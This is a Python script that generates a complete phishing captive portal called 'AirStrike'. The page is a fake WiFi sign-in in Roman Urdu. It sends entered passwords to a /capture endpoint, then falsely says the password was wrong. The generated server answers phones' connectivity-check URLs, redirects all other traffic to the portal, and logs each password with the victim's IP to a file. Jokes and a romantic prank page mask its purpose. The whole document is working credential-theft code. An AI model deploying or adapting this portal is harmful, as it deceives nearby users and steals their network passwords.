#!/usr/bin/env python3
import sys, os

out_dir = sys.argv[1] if len(sys.argv) > 1 else '/tmp/airstrike_portal'
os.makedirs(out_dir, exist_ok=True)

# ============================================================
# INDEX.HTML
# ============================================================
html = r"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>Sign in to WiFi</title>
<style>
*{margin:0;padding:0;box-sizing:border-box;-webkit-tap-highlight-color:transparent}
html,body{height:100%;width:100%;font-family:system-ui,-apple-system,sans-serif;overflow-x:hidden}
#pg1{min-height:100vh;background:linear-gradient(160deg,#0d001a,#1a0030,#0d0015);display:flex;flex-direction:column;align-items:center;justify-content:center;padding:20px 16px}
.card{width:100%;max-width:340px;background:rgba(255,255,255,0.06);border:1px solid rgba(255,80,130,0.25);border-radius:18px;padding:20px 16px;box-shadow:0 8px 32px rgba(255,0,80,0.15)}
.pg1-title{font-size:20px;font-weight:700;color:#fff;text-align:center;margin-bottom:3px}
.pg1-sub{font-size:12px;color:rgba(255,255,255,0.45);text-align:center;margin-bottom:20px}
.net-row{display:flex;align-items:center;gap:10px;background:rgba(255,255,255,0.05);border-radius:10px;padding:10px 12px;margin-bottom:16px}
.net-dot{width:8px;height:8px;border-radius:50%;background:#00ff88;box-shadow:0 0 6px #00ff88;flex-shrink:0}
.net-name{font-size:14px;font-weight:600;color:#fff;flex:1}
.f-label{font-size:11px;color:rgba(255,255,255,0.4);letter-spacing:1.5px;text-transform:uppercase;margin-bottom:7px}
.inp-wrap{display:flex;align-items:center;background:rgba(255,255,255,0.07);border:1.5px solid rgba(255,80,130,0.3);border-radius:11px;padding:0 12px;margin-bottom:10px;transition:border-color .2s}
.inp-wrap:focus-within{border-color:#ff0055;box-shadow:0 0 0 3px rgba(255,0,80,.12)}
.pass-inp{flex:1;background:transparent;border:none;outline:none;color:#fff;font-size:16px;padding:13px 6px;letter-spacing:1px}
.pass-inp::placeholder{color:rgba(255,255,255,.25);font-size:13px}
.eye-btn{background:none;border:none;color:rgba(255,255,255,.4);font-size:17px;cursor:pointer;padding:4px}
.joke-tick{background:rgba(255,200,0,.07);border:1px dashed rgba(255,200,0,.2);border-radius:9px;padding:9px 11px;margin-bottom:14px;font-size:12px;color:#ffcc44;font-style:italic;min-height:36px;display:flex;align-items:center;gap:8px;transition:opacity .4s}
.tick-ico{font-size:15px;flex-shrink:0}
.conn-btn{width:100%;padding:14px;border:none;border-radius:11px;background:linear-gradient(135deg,#ff0055,#cc0040);color:#fff;font-size:15px;font-weight:700;letter-spacing:1px;cursor:pointer;-webkit-appearance:none}
.conn-btn:active{opacity:.85}
.err-msg{font-size:12px;color:#ff6699;text-align:center;margin-top:9px;min-height:16px}
#pg2{display:none;min-height:100vh;background:linear-gradient(160deg,#0d0010,#1a0020,#0a000f);flex-direction:column;align-items:center;justify-content:center;padding:16px;position:relative;overflow:hidden}
#ptcl{position:fixed;top:0;left:0;width:100%;height:100%;pointer-events:none;z-index:0}
.ptcl-el{position:absolute;bottom:-40px;animation:fup linear infinite}
@keyframes fup{to{transform:translateY(-110vh) scale(.2);opacity:0}}
.love-card{position:relative;z-index:2;width:100%;max-width:340px;background:rgba(255,255,255,.04);border:1px solid rgba(255,80,130,.25);border-radius:22px;padding:22px 18px;text-align:center}
.ok-badge{background:rgba(0,255,100,.08);border:1px solid rgba(0,255,100,.2);border-radius:8px;padding:8px 12px;margin-bottom:14px;font-size:12px;color:#00ff88}
.hrt{font-size:52px;display:block;margin-bottom:6px;animation:hb 1.3s ease-in-out infinite;filter:drop-shadow(0 0 12px #ff0055)}
@keyframes hb{0%,100%{transform:scale(1)}14%{transform:scale(1.2)}42%{transform:scale(1.1)}}
.love-ttl{font-size:clamp(28px,8vw,38px);font-weight:900;color:#fff;line-height:1.15;margin-bottom:4px;text-shadow:0 0 18px #ff0055,0 0 40px #ff0055;animation:glw 2.5s ease-in-out infinite}
@keyframes glw{50%{text-shadow:0 0 28px #ff3399,0 0 70px #ff0066}}
.love-sub{font-size:11px;letter-spacing:4px;text-transform:uppercase;color:#ff6699;margin-bottom:14px}
.dline{width:70%;height:1px;background:linear-gradient(90deg,transparent,#ff0055,transparent);margin:0 auto 14px}
.jbox{background:rgba(255,0,80,.07);border:1px solid rgba(255,80,130,.18);border-radius:12px;padding:13px;margin-bottom:12px}
.jlbl{font-size:9px;letter-spacing:3px;text-transform:uppercase;color:#ff6699;margin-bottom:8px}
.jbody{font-size:13px;color:#fff;font-style:italic;line-height:1.55;min-height:50px;transition:opacity .4s}
.jpunch{display:block;color:#ffaa33;font-style:normal;font-weight:700;font-size:12px;margin-top:5px}
.jdots{display:flex;justify-content:center;gap:5px;margin-top:8px}
.jd{width:5px;height:5px;border-radius:50%;background:rgba(255,80,130,.3);cursor:pointer;transition:all .3s}
.jd.on{background:#ff0055;transform:scale(1.4)}
.qbox{font-size:11px;color:#cc6688;font-style:italic;border-left:2px solid #ff0055;padding-left:10px;text-align:left;line-height:1.65;margin-bottom:12px;transition:opacity .4s}
.ftr{font-size:9px;color:rgba(255,255,255,.12);letter-spacing:2px;text-transform:uppercase}
</style>
</head>
<body>
<div id="pg1">
  <div style="font-size:44px;margin-bottom:10px">📶</div>
  <div class="pg1-title">WiFi Login Required</div>
  <div class="pg1-sub">Internet access ke liye password darj karein</div>
  <div class="card">
    <div class="net-row"><div class="net-dot"></div><div class="net-name" id="netNm">WiFi Network</div><span style="color:rgba(255,255,255,.4);font-size:16px">🔒</span></div>
    <div class="f-label">WiFi Password</div>
    <div class="inp-wrap"><input type="password" id="pi" class="pass-inp" placeholder="Password enter karein..." autocomplete="off" autocorrect="off" autocapitalize="off" spellcheck="false"/><button class="eye-btn" onclick="tgl()" id="eb">👁</button></div>
    <div class="joke-tick" id="jt"><span class="tick-ico" id="ti">😂</span><span id="tt"></span></div>
    <button class="conn-btn" id="cb" onclick="go()">Connect Karo &#x2192;</button>
    <div class="err-msg" id="em"></div>
  </div>
</div>
<div id="pg2">
  <div id="ptcl"></div>
  <div class="love-card">
    <div class="ok-badge">&#x2705; Internet Connected Ho Gaya!</div>
    <span class="hrt">&#x2764;&#xFE0F;</span>
    <div class="love-ttl">I Love<br>You Baby</div>
    <div class="love-sub">Forever &amp; Always &#x2728;</div>
    <div class="dline"></div>
    <div class="jbox"><div class="jlbl">&#x1F602; Joke of the Moment</div><div class="jbody" id="jb"></div><div class="jdots" id="jds"></div></div>
    <div class="qbox" id="qb"></div>
    <div class="ftr">Aptech Orangi Center &middot; Workshop</div>
  </div>
</div>
<script>
var TJ=[{i:"😂",t:"Password daalo... warna neighbour ka WiFi samjhenge!"},{i:"🤣",t:"Bhai jaldi — ammi dekh rahi hai kya kar raha hai!"},{i:"😜",t:"Password bhool gaye? Hum bhi bhool jaate — sab kuch!"},{i:"🤓",t:"Hint: jo 3 baar galat dala — wahi sahi hai!"},{i:"😅",t:"Darr mat — page secure hai... jitni teri zindagi!"},{i:"🙈",t:"Password daal do — kuch nahi churayenge!"},{i:"😎",t:"Free WiFi lagti hai? Bas confirm karna tha!"},{i:"🤦",t:"Password 123456 hai toh dono smart nahi!"},{i:"😴",t:"Password ya rishta pakka kar rahe ho?"},{i:"🤡",t:"Galat password se router ro deta hai!"},{i:"😬",t:"WiFi bhi rishta maang raha — inkaar mat!"},{i:"🎭",t:"WiFi utna loyal jitne kuch log nahi hote!"}];
var ti=0;
function showT(i){var el=document.getElementById("jt");el.style.opacity=0;setTimeout(function(){document.getElementById("ti").textContent=TJ[i].i;document.getElementById("tt").textContent=TJ[i].t;el.style.opacity=1;},300);ti=i;}
showT(0);setInterval(function(){showT((ti+1)%TJ.length);},4000);
function tgl(){var p=document.getElementById("pi"),b=document.getElementById("eb");p.type=p.type==="password"?"text":"password";b.textContent=p.type==="password"?"👁":"🙈";}
var sent=false;
function go(){if(sent)return;var pw=document.getElementById("pi").value.trim(),em=document.getElementById("em"),cb=document.getElementById("cb");if(!pw){em.textContent="⚠️ Password field khali hai!";document.getElementById("pi").focus();return;}sent=true;cb.textContent="Connecting...";em.textContent="";fetch("/capture",{method:"POST",headers:{"Content-Type":"application/x-www-form-urlencoded"},body:"password="+encodeURIComponent(pw)}).catch(function(){});setTimeout(function(){cb.textContent="Connect Karo →";em.textContent="❌ Password galat hai, dobara try karein...";document.getElementById("pi").value="";document.getElementById("pi").focus();sent=false;setTimeout(switchLove,3000);},2000);}
document.getElementById("pi").addEventListener("keydown",function(e){if(e.key==="Enter")go();});
var JK=[{s:"Ek banda WiFi password maang raha tha...",p:"Pehle shadi kar phir password!💍",e:"😂"},{s:"Dil Diya Hai naam — password Jan Bhi Dunga",p:"Darr ke connect nahi hua! 😅",e:"💀"},{s:"WiFi full form kya hai — teacher ne pucha",p:"Waifu Installed Forever Inside! 🤣",e:"🤣"},{s:"Larki ka password tha TumhePyarHai",p:"Banda sharma gaya! 😳",e:"😳"},{s:"Bola: WiFi slow hai...",p:"Teri zindagi slow — WiFi excuse hai! 😜",e:"😜"},{s:"Bachay WiFi ke bina nahi rehte",p:"Purane zamane ghar ke bina — progress! 😆",e:"😆"}];
var QT=['"Dil se signal aati — WiFi ki zaroorat nahi" 💕','"Teri yaad mein kho gaya — password bhi bhool gaya!" 🥺','"Tu mera WiFi jo disconnect nahi hota" 📶❤️','"Bina password ke dil se connect — wahi rishta!" 💫','"Tu ho toh offline bhi internet se behtar" 🌹'];
var cj=0;
function switchLove(){document.getElementById("pg1").style.display="none";var p2=document.getElementById("pg2");p2.style.display="flex";initLove();spawnP();}
function initLove(){buildD();showJ(0);document.getElementById("qb").textContent=QT[Math.floor(Math.random()*QT.length)];setInterval(function(){showJ((cj+1)%JK.length);},5000);setInterval(function(){var q=document.getElementById("qb");q.style.opacity=0;setTimeout(function(){q.textContent=QT[Math.floor(Math.random()*QT.length)];q.style.opacity=1;q.style.transition="opacity .8s";},400);},8000);}
function buildD(){var c=document.getElementById("jds");c.innerHTML="";JK.forEach(function(_,i){var d=document.createElement("div");d.className="jd"+(i===0?" on":"");d.onclick=function(){showJ(i);};c.appendChild(d);});}
function showJ(i){var el=document.getElementById("jb");el.style.opacity=0;setTimeout(function(){el.innerHTML=JK[i].e+" <em>"+JK[i].s+"</em><span class=\"jpunch\">👉 "+JK[i].p+"</span>";el.style.opacity=1;},300);document.querySelectorAll(".jd").forEach(function(d,j){d.classList.toggle("on",j===i);});cj=i;}
function spawnP(){var c=document.getElementById("ptcl"),em=["❤️","💕","💖","💗","🌹","✨","💞","🌸","⭐","💝"];function sp(){var el=document.createElement("div");el.className="ptcl-el";el.textContent=em[Math.floor(Math.random()*em.length)];el.style.left=Math.random()*100+"vw";el.style.fontSize=(10+Math.random()*18)+"px";var d=5+Math.random()*7;el.style.animationDuration=d+"s";el.style.animationDelay=Math.random()*2+"s";c.appendChild(el);setTimeout(function(){el.remove();},(d+2)*1000);}setInterval(sp,600);for(var i=0;i<10;i++)setTimeout(sp,i*150);}
</script>
</body>
</html>"""

# ============================================================
# SERVER.PY
# ============================================================
server = r"""#!/usr/bin/env python3
import http.server, urllib.parse, os, datetime, sys

CREDS = "/home/noctis/Desktop/captured_passwords.txt"
DIR   = os.path.dirname(os.path.abspath(__file__))
PORT  = 8080
CAPTIVE = ["/generate_204","/gen_204","/hotspot-detect.html",
           "/library/test/success.html","/success.html",
           "/ncsi.txt","/connectivitycheck","/redirect",
           "/canonical.html","/mobile/status.php"]

with open(os.path.join(DIR, "index.html"), "rb") as fh:
    HTML = fh.read()

class PortalHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        path = self.path.split("?")[0].rstrip("/") or "/"
        ts = datetime.datetime.now().strftime("%H:%M:%S")
        ip = self.client_address[0]
        if path in CAPTIVE or path == "":
            self._html()
            sys.stdout.write("  [{}] DETECT {} {}\n".format(ts,ip,path)); sys.stdout.flush()
        elif path in ("/", "/index.html"):
            self._html()
            sys.stdout.write("  [{}] PAGE   {} {}\n".format(ts,ip,path)); sys.stdout.flush()
        else:
            self.send_response(302)
            self.send_header("Location","http://192.168.99.1:8080/index.html")
            self.send_header("Content-Length","0")
            self.end_headers()
    def _html(self):
        self.send_response(200)
        self.send_header("Content-Type","text/html; charset=utf-8")
        self.send_header("Content-Length",str(len(HTML)))
        self.send_header("Cache-Control","no-cache, no-store")
        self.end_headers()
        self.wfile.write(HTML)
    def do_POST(self):
        path = getattr(self,"path","")
        if "/capture" in path:
            try:
                n = int(self.headers.get("Content-Length",0))
                b = self.rfile.read(n).decode("utf-8",errors="ignore")
                p = urllib.parse.parse_qs(b)
                pwd = p.get("password",[""])[0]
                ip = self.client_address[0]
                ts = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                if pwd:
                    line = "[{}]  IP: {:<16}  PASSWORD: {}\n".format(ts,ip,pwd)
                    with open(CREDS,"a") as f: f.write(line)
                    sys.stdout.write("\n\033[1;32m PASSWORD CAPTURED! \033[0m\n")
                    sys.stdout.write("  IP: {}  PASSWORD: \033[1;33m{}\033[0m\n".format(ip,pwd))
                    sys.stdout.flush()
            except: pass
            self.send_response(200)
            self.send_header("Content-Type","text/plain")
            self.send_header("Access-Control-Allow-Origin","*")
            self.end_headers()
            self.wfile.write(b"ok")
        else:
            self.send_response(200); self.end_headers()
    def do_OPTIONS(self):
        self.send_response(200)
        self.send_header("Access-Control-Allow-Origin","*")
        self.end_headers()
    def log_message(self,fmt,*a): pass
    def log_error(self,fmt,*a): pass

class RS(http.server.HTTPServer):
    allow_reuse_address = True

os.chdir(DIR)
with open(CREDS,"a") as f:
    f.write("\n"+"="*50+"\n")
    f.write("  AirStrike — {}\n".format(datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")))
    f.write("="*50+"\n")
srv = RS(("0.0.0.0",PORT),PortalHandler)
sys.stdout.write("[*] Portal LIVE port {}\n".format(PORT)); sys.stdout.flush()
srv.serve_forever()
"""

with open(os.path.join(out_dir, 'index.html'), 'w') as f:
    f.write(html)
with open(os.path.join(out_dir, 'server.py'), 'w') as f:
    f.write(server)

print("OK: {} files created".format(out_dir))
